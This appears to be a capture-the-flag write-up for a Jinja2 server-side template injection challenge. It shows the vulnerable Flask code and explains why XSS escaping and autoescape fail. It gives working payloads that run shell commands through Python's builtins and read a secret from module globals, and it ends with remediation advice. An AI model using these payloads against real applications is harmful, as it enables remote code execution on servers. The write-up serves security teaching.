# Challenge 2 — Phantom Patch

**Category:** SSTI (Server-Side Template Injection)
**Flag:** `CTF_CR2{SSTI_BEATS_AUT0ESCAPE_EVERY_T1ME}`

## Target

```
POST /api/c2/register-reviewer   {"reviewer_id": "r1", "reviewer_name": "..."}
POST /api/c2/annotate            {"reviewer_id": "r1", "comment": "...", "severity": "low"}
```

```python
def _sanitise(name: str) -> str:
    name = name.replace('&', '&amp;')
    name = name.replace('<', '&lt;')
    name = name.replace('>', '&gt;')
    return name                    # { } ' " . _ [ ] ( ) untouched

def register_reviewer(self, reviewer_id, reviewer_name):
    safe_name = _sanitise(reviewer_name)
    template_src = (
        "<div class='review-card'>"
        f"  <span class='badge'>{safe_name}</span>"        # <-- f-string injection
        "  <span class='comment'>{{ comment | e }}</span>"
        "  <span class='sev'>{{ severity | e }}</span>"
        "</div>"
    )
    self._cache[reviewer_id] = self.env.from_string(template_src)  # compiled HERE
```

`self.env = jinja2.Environment(autoescape=jinja2.select_autoescape(['html','xml']))`

## 1. The vulnerability

Server-Side Template Injection. `reviewer_name` is dropped into the **Jinja2
template source string** via an f-string, *before* that string is compiled
with `env.from_string()`. A blocklist additionally screens for
`<script`, `javascript:`, `onerror=`, `onload=` — XSS patterns, not template
syntax.

## 2. Why the code fails

The ticket was originally an XSS report, and the fix was scoped entirely to
XSS: escape `& < >`, turn on Jinja2 autoescape, close the ticket. Two
assumptions baked into that fix turn out to be wrong:

1. **"Sanitised for XSS" was treated as "safe to embed anywhere."**
   `_sanitise()` only strips characters dangerous in *rendered HTML*. It
   does nothing to `{` `}`, which are irrelevant to XSS but are exactly the
   delimiters Jinja2 uses to mark executable expressions.
2. **Autoescape was assumed to cover this code path.** `autoescape=True`
   escapes the *output* of `{{ variable }}` substitutions at render time.
   It has no effect on what gets compiled as template *logic* — and here,
   `reviewer_name` isn't a render-time variable at all. It's spliced into
   the literal template text via an f-string, so by the time
   `env.from_string()` runs, a payload containing `{{ ... }}` is no longer
   "the reviewer's name" — it's live Jinja2 expression syntax that gets
   compiled into the template itself.

This is also a second-order/stored issue: the payload is supplied at
`register-reviewer` time but only executes later, at `annotate` time, when
the cached template is rendered — easy to miss if a review only inspects
the registration handler in isolation.

Because this `Environment` has no sandboxing, an executed Jinja2 expression
can walk `__class__` / `__mro__` / `__globals__` / `__builtins__` chains to
reach arbitrary Python objects — including `os.popen` and the running
process's own module namespace.

## 3. Impact

Full remote code execution inside the Flask process. Beyond pulling
sensitive constants from process memory (as below), this is equivalent to
unauthenticated RCE: shell commands, filesystem access, pivoting further
into the host.

## 4. Exploit

**Confirm RCE:**
```python
payload = "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}"
requests.post(url + "/api/c2/register-reviewer",
               json={"reviewer_id": "r1", "reviewer_name": payload})
requests.post(url + "/api/c2/annotate",
               json={"reviewer_id": "r1", "comment": "x", "severity": "low"})
# -> "uid=0(root) gid=0(root) ..."
```

**Pull the flag straight from the app's module globals:**
```python
payload = ("{{ self.__init__.__globals__.__builtins__"
           ".__import__('sys').modules['__main__'].FLAG_2 }}")
```

Full script: [`../exploits/c2_exploit.py`](../exploits/c2_exploit.py)

## 5. Remediation

- Never build template **source** from user input. Keep the template
  static and pass user data in only as render-time variables:
  ```python
  template_src = ("<div class='review-card'>"
                   "<span class='badge'>{{ name|e }}</span>"
                   "<span class='comment'>{{ comment|e }}</span>"
                   "<span class='sev'>{{ severity|e }}</span></div>")
  tmpl.render(name=reviewer_name, comment=comment, severity=severity)
  ```
- If a dynamic template is unavoidable, use a sandboxed environment (e.g.
  `jinja2.sandbox.ImmutableSandboxedEnvironment`) — but the real fix is
  "don't compile user input as template source" in the first place.
- Don't rely on blocklists of HTML/script substrings as a security
  boundary; they address XSS syntax, not template syntax.
